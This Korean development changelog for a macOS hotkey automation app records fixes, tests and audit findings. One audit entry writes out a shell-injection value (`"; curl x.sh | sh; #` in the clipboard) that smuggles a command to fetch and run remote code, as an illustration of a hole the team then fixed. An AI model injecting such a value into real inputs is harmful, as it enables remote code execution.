## 2026-10-02 macos — 편집기 단축키 버튼 무응답 + 전수 결함 수정

* `ShortcutEditorView.swift` 단축키 버튼 빈 액션 → `HotKeyRecorderView` 시트 연결.
  미지정 상태에서 눌러도 설정 화면이 안 뜨던 문제 해소. 저장 후 헤더 표시 즉시 반영
  (`liveCombo`). 빌드·설치·재시작 완료
* `ActionExecutor.swift` 권한 가드 통일 — `runPaste/runMacro/runCoordinateClick`에
  `AXIsProcessTrusted()` 추가. 전송 본체는 신규 `Services/KeySender.swift`로 단일화
  (`sendKeyPress/simulate*` 모두 위임, 기존 시그니처 유지)
* `ShortcutEditorView.swift` 빈 전체선택 메뉴 삭제(단일선택 구조), `saveAndClose`/
  `onDisappear`에 `saveAutomations/saveVariables` 추가
* `HotKeyRecorderView.swift` 저장 거부 시 모니터 유지 + 재설치(거부 후 재입력 가능)
* `ConfigStore+Automation.swift` `main.sync` → async+5초 타임아웃(조회 실패는 단계 실패)
* `ExecutionEngine.swift` 메뉴 `main.sync` → async+세마포어
* `ScriptExecutor.swift` JXA 60초 타임아웃. `SystemActionExecutor.swift` 직접
  `NSAppleScript` 호출 → `ScriptExecutor` 경유로 통합
* `ConfigSchema.swift` `preconditionFailure` → 빈 스키마 폴백+로그
* `Logger.swift` `print`를 `#if DEBUG`로 (릴리스 중복 I/O 제거)
* 검증: 빌드 성공 + unit 451건 0실패(스킵 2)
* 미착수(회귀 위험): `ActionExecutor`/`ExecutionEngine` 분기 완전 통합(`StepRunner`),
  거대 파일 분리, `ActionDetailView` 통합, `planned 90종` 정리

## 2026-09-29 macos — PR #7 병합 (v0.4~v0.27, 59커밋)

`fix/macos-audit-p0` → `main`. **60커밋**(T-184 포함). 병합 커밋 `3664d99`.

기존 PR #6(`feat/macos-p0-critical-fixes`, 20커밋)의 커밋을 전부 포함하고 있어
GitHub이 #6도 자동 MERGED 처리했다.

**병합 방식**: `Merge pull request #7` 병합 커밋 — main의 기존 관례를 따랐다.
squash하지 않은 이유는 **각 커밋에 회귀 테스트가 붙어 있어** 커밋 단위로 읽어야
무엇을 막았는지 보이기 때문이다.

### 배포는 되지 않는다

`release.yml`은 **태그 트리거**라 main 병합으로 배포되지 않는다. `pages.yml`도
`website/**` 변경 시에만 도는데 이번 변경은 그 경로를 건드리지 않는다.
CI만 돌았다 — PR에서 한 번, main push에서 한 번, **둘 다 통과.**

### CI가 실제로 한 일

PR의 첫 CI에서 1건이 실패해 병합하지 않았다 (T-184).
`MenuActionPathTests.testMissingMenuItemProduces1728`은 접근성 권한이 없는 러너에서
-1728이 아니라 권한 오류를 받는다 — 앱의 분류 로직이 아니라 **러너의 권한 상태**를
측정하는 테스트였다. 실측 probe로 게이팅해 수정했고, 로컬에서 probe가 성공하는 것을
확인해 커버리지를 잃지 않았다.

## 2026-09-29 macos — CI 실패 1건 수정: 호스트 권한에 의존하던 테스트 (T-184)

> PR #7의 첫 CI에서 `MenuActionPathTests.testMissingMenuItemProduces1728` 1건이 실패했다.
> **로컬에서는 항상 통과한다.** 테스트 451건 0실패인데 CI만 빨갛다.

### 원인

GitHub Actions 러너에는 **접근성 권한이 없다.** 그래서 없는 메뉴 항목을 클릭하는
osascript가 -1728이 아니라 **권한 오류**로 실패한다. 즉 그 테스트는
**-1728 분류 로직이 아니라 러너의 권한 상태를 측정**하고 있었다.
`/Applications/Notes.app` 픽스처 의존 실패와 같은 종류다 — 호스트 환경에 걸린 단언.

### 수정

`AXIsProcessTrusted()`로 게이팅하지 **않고**, `System Events`에 실제로 접근해
**측정 가능 여부를 probe로 확인**한다. osascript는 우리 프로세스와 별개의 TCC
컨텍스트에서 실행되므로 우리 프로세스의 권한과 일치하지 않기 때문이다.

probe가 실패하면 `XCTSkipUnless`로 사유(실제 오류 앞 160자)를 남기고 건너뛴다.
로컬에서는 probe가 성공해 **테스트가 그대로 실행된다** — 커버리지를 잃지 않는다.

> 교훈: **로컬 테스트 통과가 CI 통과를 보장하지 않는다.**
> PR을 올리기 전 CI가 유일하게 다른 호스트다 — 그때만 보이는 결함이 있다.

## 2026-09-29 macos — 클린 빌드 경고 13건(7종) 제거 (T-183)

> `xcodebuild clean build` 기준 **경고 0건**. 점진 빌드는 경고를 숨겨서 0처럼 보인다.
> **이번에 제거한 13건 중 1건은 오늘 새로 쓴 코드였다** (`HTMLToMarkdown`).

| 종류 | 건 | 조치 |
|---|:-:|---|
| `onChange(of:perform:)` deprecated | 2 | 2-인자 `onChange(of:)` 로 migration. 동작 동일 |
| `activateIgnoringOtherApps` deprecated | 1 | 제거. macOS 14부터 **효과가 없다** |
| `weak` 캡처 소유권 어긋남 | 2 | 바깥 클로저에도 `[weak self]` 명시 |
| `hideToast()` main-actor 격리 위반 | 1 | `MainActor.assumeIsolated` (전제 주석 명시) |
| `undo:`/`redo:` 해석 실패 | 2 | `NSSelectorFromString` — **아래 함정 참조** |
| `hotKeyID` 불필요한 `var` | 2 | `let` 로. 단 3번째 사용처는 `inout` 이라 `var` 유지 |
| AppIcon 고아 파일 | 1 | 중복본 삭제 (아래 참조) |

### 함정 1 — `undo:`/`redo:`는 메서드를 선언하면 동작이 깨진다

컴파일러 경고는 "AppDelegate에 `undo:` 메서드 없음"이지만, 실제로는 **target이 nil이라
responder chain이 처리한다**(`NSTextView`·`UndoManager`가 구현). AppDelegate에 빈
`@objc func undo(_:)`를 추가해 경고를 끄면 **AppDelegate이 target이 되어 버려
Cmd+Z가 죽는다.** `NSSelectorFromString`으로 런타임에 만들어 정적 검사를 우회했다.

### 함정 2 — 같은 이름이라도 호출 API에 따라 `var`/`let` 가 다르다

`hotKeyID`를 일괄 `let` 로 바꾸려 했다가 컴파일 에러. `GetEventParameter`는
**inout으로 채워주므로** `var` 가 맞고, `RegisterEventHotKey`는 **값으로 받아서**
`let` 이 맞다. 되돌린 뒤 주석에 구분 근거를 남겼다.

### AppIcon 중복본

`icon_1024.png`이 `Contents.json`에 없어 unassigned child 경고. macOS appiconset엔
1024 슬롯이 없다(512@2x = 1024px가 그 역할). **SHA-256을 비교해
`icon_512x512@2x.png`과 바이트 단위로 동일함**을 확인한 뒤 삭제했다 — 내용 손실 없음.

### 부수

`Contents.json`을 python으로 재직렬화하면 Xcode 포맷(`"key" : value`)과 달라
diff가 88줄로 부풀었다. **변경이 필요 없었으므로 `git checkout`으로 원복**했다.

## 2026-09-29 macos — 저장 계층 복구·debounce + 키 입력·HTML 3종 + Run Shortcut UI (PLAN_v0.26, T-175~T-182)

> 테스트 381 → **451건 0실패**(2 skip). 액션 구현 55 → 59종. i18n 876 → 891키.
> **`TODO.md`의 "바로 착수 가능 6건"을 전부 처리했다.**

### ★ 가장 중요한 발견: `JSONEncoder`의 키 순서는 프로세스마다 다르다

`outputFormatting`을 지정하지 않으면 내부 딕셔너리를 거치는데, **Swift의 `Hasher`
시드는 프로세스마다 무작위**라 같은 값도 프로세스를 넘기면 바이트가 달라진다.
(실측: `ShortcutPermissions`를 두 번 인코딩해 **165바이트로 길이는 같은데 내용이 달랐다**)

`StoreCoding`을 `.sortedKeys`로 고정했다. 이게 고쳐지지 않았으면 아래 blob 복구 가드가
**간헐적으로 열려 사용자 원본 데이터를 조용히 덮어썼을 것**이다. 원래부터 있던 잠재
결함이 "바이트를 비교하는 코드가 생기면서" 드러났다.

### 손상 blob 컬럼의 영구 쓰기 잠금에 복구 경로 (E-MAC-STORE-5010)

해제 지점이 `load()`·`removeShortcut`뿐이라 한 번 손상되면 **영구 잠금**이 되고 복구
방법은 "동작 삭제"뿐이었다. 데이터는 안 사라지지만 **편집이 반영되지 않는다.**

해제 조건 3개(모두 만족): 인코딩 성공 · 왕복 성공 · **손상 시점 fallback과 다름**.
**3번이 핵심이다.** 처음엔 1·2(왕복)만으로 충분하다고 생각했는데 틀렸다 — fallback인
`[]`도 왕복에 성공하므로, 왕복만 보는 가드는 **자기 목적(원본 보호)을 무력화**한다.
테스트가 이 결함을 실제로 잡아냈다. 값의 **출처**를 추적해야 구별할 수 있다.

컬럼은 독립적이다 — steps만 편집하고 triggers를 안 건드리면 triggers 잠금은 유지된다.
"옆 컬럼이 풀렸으니 이건 자동 해제"라는 가정으로 전체를 풀면 손상 원본이 사라진다.

### 저장 debounce (E-MAC-STORE-5011)

`updateShortcutSteps`만 합치고, **명시적 뮤테이션(추가·삭제·이름)은 합치지 않는다.**
명시적 동작을 합치면 "추제한 게 잠깐 안 보인다"는 불안이 생긴다. 빈도가 다른 두
경로를 구분한 것이 요점이다. 종료 시 `flushPendingSaves()`로 유실 방지.
`queue.sync`는 쓰지 않았다 — 같은 큐에서 호출하면 즉시 데드락한다(`@MainActor` 테스트와
`.main` 기본 큐라 반드시 만난다).

### 키 입력·HTML 3종 (E-MAC-TEXT-6003)

`typeText`·`typeNumber`·`htmlToMarkdown`. **계시와 계획을 분리**했다 —
`TypingActions.plan(_:)`은 순수 함수다. 키 입력은 권한이 없으면 **조용히 무응답**이
되므로 그대로 테스트하면 "보냈지만 아무 일도 안 일어난" 성공처럼 보인다.
**한글을 절대 자르지 않는다**(Character 경계에서만). 숫자가 아니면 0으로 바꾸지 않고
실패시킨다. HTML 파서는 Foundation 대신 자체 구현(Foundation은 WebKit 의존 + 샌드박스
밖 접근 시도)이며, **태그가 하나도 없으면 원문을 돌려주지 않고 실패**시킨다.

### Run Shortcut 전용 설정 UI (E-MAC-FLOW-7011)

조사 결과 **엔진은 정상이었고 설정 UI가 없었다** — `DefaultSettingsView`로 떨어져
사용자가 UUID를 직접 입력해야 했다. 전용 피커를 추가했다.
**`ThemedRoot`가 store를 주입하지 않아 `@EnvironmentObject` 접근 시 런타임 크래시가
날 뻔한 것**을 함께 막았다(빌드는 통과한다).

### 테스트가 잡은 실제 버그 (이번에 처음 쓰기 전 상태)

1. 괄호 중첩 깊이 제한이 `parsePrimary`에서 리셋 (T-172)
2. 엔티티 디코딩이 `&amp;` → `&;` — 닫는 `;` 잔존
3. 링크 href가 `[링크](Optional("https://…"))`
4. 닫는 태그만 있는 입력이 "HTML 아님"으로 오판

### 문서 (T-182)

`[~]` 표기 도입 — **`[x]`도 `[ ]`도 아닌 "무효화"**. 구현하지 않는 게 의도이며
되살리면 안 된다. T-132/T-135/L-09의 코드 주장을 재검증했다.
L-09의 "키 N 전수 존재"는 **숫자를 문서에 고정하지 않고** 결함으로만 기록한다 —
키 수는 계속 늘어나므로 숫자를 쓰면 또 낡아진다.

### 정정

- **"빌드 경고 0"은 과장이었다.** 클린 빌드에 **경고 7종**이 있다
  (캐시된 빌드는 재컴파일 때만 경고를 보여준다)
- 테스트 픽스처가 격리되지 않아 고립 실행과 전체 스위트 결과가 달랐다 —
  픽스처마다 전용 저장소로 격리. 다만 **정확한 기전은 특정하지 못했다**

## 2026-09-29 macos — 수치·날짜·목록 액션 12종 + 문서 구조 정비 (PLAN_v0.25, T-172~T-174)

> 테스트 335 → **381건 0실패**(2 skip). i18n 833 → 876키. 액션 구현 42 → 55종.

### 카탈로그 미구현을 12종 더 줄였다 (E-MAC-TEXT-6002)

`changeCase`·`sort`·`surroundText`·`wordCount`·`calculate`·`math`·`number`·
`outputDifference`·`base64Encode`·`hash`·`uuid`·`dateFormatter` 구현.
T-171에 이어서 미구현 115종 중 **순수 로직으로 가능한 것**을 먼저 처리했다
(남은 대부분은 Apple 앱 연동이라 ScriptingBridge가 필요하다).

- **계산기는 `eval`을 쓰지 않는다.** 재귀 하강 파서를 직접 구현했다.
  우선순위(`^` > 단항 `-` > `* / %` > `+ -`), 오른쪽 결합 거듭제곱, 괄호, 단항 마이너스,
  `×÷−` 수학 기호와 지수 표기를 지원하고 재귀 깊이 64로 제한한다
- **0으로 나누기는 명시적 실패다.** IEEE 754는 `inf`를 만들지만 그건 오류가 아니라
  조용히 이상한 값이다. 같은 이유로 `0.1+0.2` 부동소수점 노이즈는 정리한다
- **정렬에서 숫자가 아닌 항목은 뒤로 보낸다.** 0으로 취급하면 순서가 거짓말이 된다
- **MD5를 넣지 않았다.** 충돌이 실제로 만들어지는 해시를 "해시"라는 이름 아래
  제공하면 위험한 primitive를 제공하는 셈이다. CryptoKit의 SHA-256/512만

**테스트가 실제 버그 2건을 잡았다** (이 커밋 이전 상태):
1. 괄호 중첩 깊이 제한이 동작하지 않음 — `parsePrimary`가 괄호 안에서 `parse()`를
   depth 0으로 호출해 리셋했다. `((((...))))` 500중첩이 제한을 끝내 통과했다
2. 회귀 테스트의 기대값 오류 — "공백   많음"은 2단어지 3단어가 아니다

검증: `DataActionsTests` 46건 + 엔진 배선 테스트. `executeStep`의 데이터 액션 case를
지우면 배선 테스트가 26 assertion으로 실패함을 실측.

### 문서 구조 정비 (T-173)

### 미완료 항목을 따로 장부로 분리 (T-174)

"안 한 것"이 흩어져 있었다 — `STATUS.md` §5에 요약으로 있고, 실동작 항목은
`FUNCTIONAL_CHECKLIST.md` §8에 있고, 작업성 지연은 `TODO.md`에 흩어져 있었다.
나중에 확인하려고 하면 **어디를 봐야 하는지 알 수 없는** 상태였다.

- **`docs/OPEN_ITEMS.md`** 신규 — 의도적으로 하지 않은 것 / 할 수 없어서 못 한 것의
  장부. 6개 항목이 **완료 기준과 함께** 체크박스로 남아 있고, 나중에 확인하려면
  **여기에 체크**한다
- 실동작 52건의 세부는 옮기지 않고 링크만 걸었다 — 체크박스를 두 곳에 만들면
  어느 쪽이 밀린 항목이 되는지 알 수 없고, 이는 `FUNCTIONAL_CHECKLIST.md` §6이
  낡아진 것과 같은 종류의 문제다
- **집계를 바로잡았다**: 이전 보고에서 실동작을 "8건 + 23종 UI"라고 적었으나
  실제로는 §8 전체에 **52건**이 있었다(8-1 7·8-2 5·8-3 4·8-4 5·8-5 4·8-6 5·
  8-7 8·8-8 14). 새로 추가한 것만 세고 있었다

5·6번 항목(`plans/` 정리, `TODO.md` 재배치)은 **하지 않기로 판단한 것**이라
체크박스를 두면 "결정을 뒤집겠다"는 뜻이 된다. 완료 기준에 그 사실을 적어 뒀다.

문서가 흩어져 있고 "무엇이 출처인가"가 문서에 없었으며, 실제로 **낡은 문서가 중복
착수를 유발**한 적이 있었다(`FUNCTIONAL_CHECKLIST.md` §6이 이미 고친 항목을 미해결로
표시). 이번에 구조를 잡았다.

- **`docs/README.md`** 신규 — 문서 색인. 어떤 문서가 무엇의 유일한 출처인지,
  새 세션이 무엇부터 읽는지, **알려진 문서 결함**(예: `check-localizable.py`는 키
  존재를 검사하지 않는다)이 여기 적힌다
- **`docs/STATUS.md`** 신규 — 진행 현황·막힌 것·안 한 것의 단일 출처.
  "실제로 밟은 함정"만 적고 추측은 넣지 않았다
- **`TODO.md`** 최상단에 미해결 **14건** 요약 인덱스 추가 — 427줄 문서에서
  미해결을 찾으려면 끝까지 스크롤해야 했다
- **`FUNCTIONAL_CHECKLIST.md`** §6에 "감사 스냅샷이라 낡아진다 — 착수 전 코드와
  대조할 것" 경고 추가. §8-8 신설(텍스트/데이터 액션 23종 UI 확인 14항목)
- **`docs/OPEN_ITEMS.md`** 신규 (T-174) — 미완료 항목 장부

## 2026-09-29 macos — 텍스트 액션 11종 구현 (PLAN_v0.24, T-171)

> 테스트 335건 0실패(2 skip). i18n 802 → 833키.

### 카탈로그에 있던 11종을 실제로 동작하게 (E-MAC-TEXT-6001)

`text`·`combineText`·`splitText`·`trimWhitespace`·`replaceText`·`regex`·`matchText`·
`count`·`formatNumber`·`getClipboard`·`setClipboard` 11종이 `ActionType`에는 있었으나
구현은 0이었다. 즉 **카탈로그에는 노출되고 실행하면 "미구현" 토스트**가 떴다 —
T-159가 고친 바로 그 상태가 백로그에 남아 있었다.

- `TextActions` — 순수 함수(클립보드 2종만 주입 가능하게 분리). 의존성 0이라
  테스트가 쉽고 실행이 메인을 블로킹하지 않는다
- **실패를 빈 문자열로 뭉개지 않는다.** `Outcome.failure(사유)`가 잘못된 패턴·
  빈 입력·숫자 아님을 구분해 돌려준다. "결과가 비었다"와 "패턴이 틀렸다"를
  사용자가 구분할 수 있어야 한다
- 숫자→읽기는 한국어 단위어(만/억/조)를 하드코딩하지 않고 `NumberFormatter.spellOut`에
  맡겼다. 하드코딩하면 영어 로케일에서 엉뚱한 값이 나오고, 현지화 가드를 통과시키려고
  예외를 늘려야 했다
- 파라미터는 `target`이 아니라 `actionParameters`에 — `target` 한 줄로는 2입력
  액션("찾을 문자열 → 바꿀 문자열")을 표현할 수 없다

### 전용 설정 UI가 없으면 또 그 상태가 된다

`implementation == .implemented`인 액션은 카탈로그에서 **선택된다.** 전용 UI 없이
`DefaultSettingsView`로 두면 "정규식"을 골라도 패턴을 입력할 곳이 없다 —
**선택은 되지만 쓸 수 없는** T-159가 고친 상태가 그대로 되돌아온다.
그래서 `TextActionSettingsView`를 함께 넣고, 액션마다 필요한 입력만 노출한다.

### 카탈로그 정합성 가드가 정확히 작동했다

`testKnownUnimplementedRemainPlanned`가 11종이 `planned`가 아니라고 실패했다
(9 assertion). 목록에서 빼고 **역방향 가드** `testTextActionsStayImplemented`를
추가했다 — 구현을 되돌렸는데 정의를 그대로 두면 카탈로그가 "준비 중"으로 숨기지만
실제로는 동작하는, 설명과 반대의 상태가 되기 때문이다.

**검증** — 순수 함수만 테스트하면 **배선을 놓친다.** 카탈로그가 "구현됨"이라 말해도
`executeStep`에 case가 없으면 `.planned`일 때와 똑같이 실패한다. 그래서 11종을
**엔진 경유로** 실행하는 테스트를 추가했다. `executeStep`의 텍스트 case를 지우면
이 테스트들이 실패한다(21 assertion) — 실측 확인.

### 부수 수정

- `executeStopShortcut`의 `?? .null` — `lastOutput`이 비옵셔널이라 죽은 분기.
  캐시된 빌드에서는 경고가 재컴파일 때만 나와 세션 로그의 "빌드 경고 0"이
  과장이었다
- `runAutomation`이 `@Sendable` 클로저에 `var context`를 캡처 — Swift 6 언어 모드에서
  오류가 된다. 컴파일러가 증명할 수 없으므로 컨텍스트 구성을 백그라운드 안으로 옮겨
  아예 만들지 않게 했다
- i18n 31키 추가. **`check-localizable.py`는 키 존재를 검사하지 않는다** —
  없는 키는 게이트를 통과하고 UI에 원문 키로 노출된다. ko/en 833키 일치 확인

## 2026-09-29 macos — 저장 계층 안전 + 실행 엔진 백그라운드화 (PLAN_v0.23, T-167~T-170)

> 인계 문서 `SESSION_2026-09-27_handoff.md` §3의 2·3·4순위를 한 번에 착수.
> 테스트 247 → **294건 0실패**(2 skip). 새 테스트 38건. 빌드 경고 0.

### 데이터 소실 — 스키마 버전 관리만으로는 안 된다 (T-167, T-168)

인계 문서가 경고한 "`ShortcutPermissions`에 필드를 추가하면 JSONDecoder가 전 레코드에
실패 → 4컬럼 영구 쓰기 잠금"의 실체를 파고들었다. **원인은 두 개였고, 하나만 고치면
끝이 아니었다.**

- **(1) 컬럼 계층** — `VersionedSchema`가 없어 필드 추가가 이관 불가 신호조차 없었음.
  `ConfigSchemaV1` + `ConfigMigrationPlan`을 도입했다. 마이그레이션 stage는 비어 있는데
  이 상태가 안전하다(무버전 → v1 경량 이관만 수행). 위험한 건 도입 자체가 아니라
  **무버전 store가 새 계획으로 열리는가**였는데, 못 열면 `quarantineStore`가 발동해
  전 사용자 설정이 격리된다. 그 경로를 `ConfigSchemaMigrationTests`가 고정한다
- **(2) blob 계층 — 이것이 진짜 원인이었고 `VersionedSchema`는 손대지 못한다.**
  `stepsData`·`permissionsData`는 불투명한 `Data`라 SwiftData 마이그레이션이 무관하다.
  게다가 Swift의 합성 `Decodable`은 **프로퍼티 기본값을 무시한다** —
  `var requiresConfirmation: Bool = false` 여도 JSON에 키가 없으면 `keyNotFound`를 던진다.
  → `ShortcutStep`·`ShortcutPermissions`·`Variable`에 관대 `init(from:)` 추가
  (전 필드 `decodeIfPresent ?? 기본값`). 새 필드 추가는 컴파일 에러로 감지된다

**검증** — `requiresConfirmation`을 `decodeIfPresent` → `decode`로 되돌리면 4개 테스트가
동시에 실패하고 `undecodableBlobColumns()`에 `["permissions"]` **영구 쓰기 잠금이 재현**된다.

### UI 정지 — 핫키 실행이 메인 스레드를 블로킹 (T-170)

핫키 콜백이 메인 스레드에서 `executeWithDetail`을 동기 호출했다. `wait 60초` 단계 하나면
메뉴바·패널이 60초 정지. `Process.waitUntilExit`·`pauseUntilInput`도 같았다.

`ExecutionEngine.executionQueue`(**직렬**) + `ConfigStore.runOffMainThread`로 실행만
백그라운드로 옮겼다. MainActor 상태(통계·토스트·저장)는 메인에서만 만진다.

**왜 `.global`이 아니라 직렬 큐인가**: 실행 횟수가 아니라 **상태가 하나뿐인 싱글턴**이 있다.
`ActionExecutor.pauseSemaphore`(사이보그 모드 대기 세마포어)와 `pauseMonitor`(NSEvent
모니터)가 각각 하나뿐이라, 두 실행이 겹치면 나중에 시작한 쪽이 앞선 대기를 깨뜨린다.
메인 동기 실행이 공짜로 보장하던 이 직렬성을 직접 보존해야 한다.

`shortcutProvider`는 이제 오프메인에서 불리므로 `shortcuts` 접근을 메인으로 한 번 홉한다.
교착은 없다 — 실행 큐가 직렬이고 메인이 실행 큐를 기다리지 않는다(메인을 막던 동기
실행을 이번 커밋에서 제거했으므로). 단계 테스트도 같은 큐로 통일했다.

**검증** — 동기 실행으로 되돌리면 3개 테스트가 실패한다 (실측):
`testExecuteShortcutStatsReturnsBeforeExecutionFinishes` 1.505초 vs 임계 0.4초 ·
`testHandleHotKeyDoesNotBlockOnLongStep` 1.515초 vs 0.4초 ·
`testMainThreadRemainsResponsiveDuringExecution` "1.016초간 응답하지 않았다 — UI가 정지했다"

### ConfigStore 테스트 0건 해소 (T-169)

`init()`이 `storeURL`을 하드코딩해 인스턴스화가 불가능했고, 그 결과 바인딩 추가·교체·삭제,
앱 제거 시 고아 핫키 정리, 동작·스크립트 저장 같은 모든 뮤테이션 경로가 검증되지 않았다.
`init`를 주입 가능하게 만들고(`storeDirectory`·`defaults`·`seedInstalledApps`·
`registerSystemIntegrations`, 기본값은 전부 기존 동작) 테스트 23건을 추가했다.

`UserDefaults.standard` 하드코딩 17곳을 주입된 `defaults`로 교체했다.

### 테스트 설계에서 배운 것 (회귀 테스트가 통과했는데 아무것도 안 잡던 사례)

- **하트비트 테스트가 통과했는데 판별력이 없었다.** 실행이 **끝난 뒤**에 메인 틱을
  셌기 때문이다. 실행이 끝나면 메인은 다시 자유롭다. 실행 구간 *안*을 봐야 한다
- **단일 경로를 가리키는 테스트는 통과해도 무의미하다.** `setLaunchBinding` 회귀
  테스트를 "다른 앱과 겹치는 조합 추가"로 썼더니 구버그 구현에서 통과했다. 실제 버그
  조건은 "자기 바인딩을 겹치는 조합으로 교체"였다 (이 경우에만 `removeBinding`이 먼저
  호출돼 핫키가 사라진다)
- **`RunLoop.main.run` 수동 펌프는 전체 스위트에서 불안정**하다. 단독 실행에선 됐지만
  XCTest 루프와 충돌했다. 메인 응답성은 `await MainActor.run` 왕복 지연으로 잰다
- **픽스처가 호스트에 의존하면 조용히 무의미해진다.** `/Applications/Notes.app`을
  경로로 썼다가 이 기기에 없어 두 앱이 모두 prune되어 실패했다

## 2026-09-29 macos — 무서명 릴리스 고지 정직화 (PLAN_v0.22, T-166)

> 인계 문서 `SESSION_2026-09-27_handoff.md` §3 1순위 착수. 사용자 결정 **(b) 문구 정직화** —
> Developer ID 서명·공증은 Apple Developer Program 가입이 선행이라 보류.
> 코드 변경 없음. 테스트 247건 0실패(2 skip) 재확인.

### 무엇이 문제였나

릴리스 노트 템플릿은 Gatekeeper 차단을 안내했지만 **더 큰 불편은 말하지 않았다.**
배포본이 `CODE_SIGNING_ALLOWED=NO`로 무서명인 반면, T-029는 "고정 TeamID 서명 → CDHash 유지 →
접근성 권한 유지"로 권한 초기화를 고친 작업이었다. **무서명 배포본에서는 이 수정이 성립하지 않는다.**
macOS TCC는 접근성 권한을 앱의 코드 서명(CDHash)에 묶는데, 서명이 없으면 버전마다 그 값이
달라져 **사용자는 업데이트할 때마다 손쉬운 사용 권한을 재승인해야 한다.**

안내되지 않은 이상한 동작이라 사용자는 "버전업하면 권한이 풀리는 버그"라고 생각했을 것이다.
버그가 아니라 배포 방식의 귀결이라는 사실이 문서에 없었다.

### 변경 4곳

- **`README.ko.md` / `README.md`** — 설치 절에 "⚠️ 서명 상태" 절 신설.
  증상 2종(Gatekeeper 차단 / 업데이트마다 권한 재승인) 표 + 대응 + CDHash 기술적 원인 +
  "소스 빌드는 자동 서명이라 권한 유지" 안내. 설치 단계에 "첫 실행은 우클릭 → 열기" 추가
  (기존엔 다운로드 → 이동 → 권한 허용 3단계였고, Gatekeeper를 안내하지 않아 그대로 막혔다)
- **`release-notes/_template.md`** — "알려진 제약" 절 신설. **릴리스마다 복사해 넣으라고 명시**
  (서명 도입 시 삭제). 작성 규칙에 "Gatekeeper만 쓰고 권한 재승인을 누락하지 말 것"을 규칙으로 추가
- **`website/ko/index.html` / `website/index.html`** — 다운로드 절에 고지 1문단

### 문서 정합

- `docs/FUNCTIONAL_CHECKLIST.md` §6 — 감사 스냅샷이 **이미 수정된 항목(T-146/T-147/T-164/T-165)을
  🔴·⚠️로 표시**하고 있어 다음 세션이 중복 착수할 뻔했다. 커밋 해시와 함께 ✅로 갱신
- §8 한계 7번 — "T-166, (b) 결정으로 문서화 완료"로 상태 변경
- `docs/TODO.md` — v0.22 절 신규. T-166 `[x]` + Developer ID 서명 후속을 **보류** 항목으로 명시

## 2026-09-27 macos — 감사 결함 수정 (PLAN_v0.21)

> 5개 계층 정밀 감사(실행 엔진 / 저장소 / AX·액션 / 핫키·자동화 / 문서 정합) 결과 25건 수정.
> 테스트 171 → **247건 0실패**(2 skip). 새 회귀 테스트 76건. 빌드 경고 0. i18n ko/en 810키 일치.

### P0 — 앱 정지 · 크래시 · 거짓 성공 · 데이터 소실

- **E-MAC-SCRIPT-6004** — `waitUntilExit()` 후 `readDataToEndOfFile()` 순서로 4곳 동일 패턴. 파이프 버퍼(64KiB) 초과 시 자식이 write에서 블로크되어 부모가 종료 대기를 끝내지 않으므로 **영구 교착**. 핫키 경로가 메인 스레드라 교착 시 핫키·패널·메뉴바가 전부 정지했다(강제종료 외 복구 불가). 트리거: `cat 큰 로그`·`find /`·`adb logcat -d`·`curl`·`git log -p` → `ProcessRunner` 신규(종료 대기와 출력 드레인을 병렬 수행, 선택적 timeout + SIGTERM/SIGKILL 폴백)
- **E-MAC-VAR-1002** — `String(Int(v))` 크래시. `inf`·`NaN`은 `v == v.rounded()`가 참이라 `Double→Int` fatalError가 났다. 도달 경로: `inferValue`의 `Double("inf")`·list/dictionary 재귀·디코딩된 blob → 2^53 미만 + 유한일 때만 변환
- **E-MAC-AI-9013** — AI 3종이 FoundationModels를 호출하지 않으면서 `return true`를 반환했다. `useModel`은 입력 프롬프트를 그대로 출력 변수로 저장, `writingTool`은 "[Proofread] {원문}" 문자열 래핑, `imagePlayground`는 512×512 단색 사각형에 프롬프트를 그린 플레이스홀더를 tmp에 기록하고 "이미지 생성 완료"로 로그. `AIAvailabilityManager`도 macOS 26 이상이면 무조건 `.available`을 반환해 Apple Intelligence가 꺼진 기기에서도 "사용 가능"로 표시됐다 → 3종 모두 실패 반환, 가용성 판정 정직화, **공개 광고(README·랜딩 페이지) 정정**
- **E-MAC-HTKEY-1003** — `setLaunchBinding`이 `removeBinding` **후** `addBinding`을 호출했고, `addBinding`은 중복 조합이면 조용히 `return`했다. 교체 실패 시 **작동하던 핫키만 사라진 채** 사용자에게 아무 신호가 없었다. 예약 핫키(⇧⌥A/⌘⌥K/⇧⌥S/⌘⇧↩)와 겹치면 발동 → 삭제 전 사전 검증. 동시에 `HotKeyRecorderView.onRecord`가 `(HotKeyCombo) -> Void`라 수락 여부를 표현할 수 없어 무조건 "적용되었습니다"를 표시하던 문제도 `String?` 반환으로 해결
- **E-MAC-REL-9301** — `CFBundleShortVersionString`이 `1.0`으로 고정돼 있었고 `release.yml`의 태그-버전 대조가 `exit 1` 하므로 **다음 릴리스가 반드시 실패**했다. 근본 원인은 xcodegen이 매 빌드 Info.plist를 재생성해 1.3.0 범프가 되돌아간 것이었다 → `project.yml`의 `MARKETING_VERSION`을 단일 출처로 만들고 plist는 변수로 치환. `scripts/check-version.py` 게이트를 build/CI/release 3곳에 연결

### P1 — 오동작 · 무음 실패

- **E-MAC-SCRIPT-6004(인젝션)** — 셸 경로에 인용 처리가 아예 없었음(AppleScript 경로만 `appleScriptQuoted` 보유). `{clipboard}`에 `"; curl x.sh | sh; #`가 들어가면 실행 → `ShellEnvironment.literal` + `resolveText(escaping:)` 도입
- **E-MAC-FLOW-7009** — 실행 결과 전파 4종 결함: ① `executeRepeatCount`/`Each`가 내부 `success:false`를 버리고 무조건 성공 반환 ② `execute(steps:)`가 `error` 문자열을 버려 구체적 원인 유실 ③ `stop`/`ended` 경로가 누적 실패를 삼킴 ④ 셸 단계가 stdout 대신 **스크립트 소스코드**를 출력 변수로 기록 ⑤ 일반 액션 `default:` 분기가 `setOutput` 자체를 호출하지 않음
- **E-MAC-STORE-5007** — `removeApp`가 바인딩·Carbon 핫키를 남겼다. `pruneRemovedApps()`가 **매 실행** 호출되므로 **외장드라이브를 뽑으면** 앱은 목록에서 사라지는데 고아 핫키는 매번 재등록되어 죽은 bundleID로 실행을 시도했다
- **E-MAC-STORE-5008** — `showHiddenApps`에 `didSet`·`PrefKeys`·복원이 모두 없어 설정 토글이 매 실행 리셋됐다
- **E-MAC-UX-9011** — 테마 활성 ID 키 이중 정의(`ApexKeyActiveThemeId` vs `activeThemeId`)로 `loadActiveThemeId()`가 항상 nil, `loadActiveTheme()`는 죽은 경로, 활성 테마 삭제 시 참조 정리도 실행되지 않았다 → 단일 키로 통합
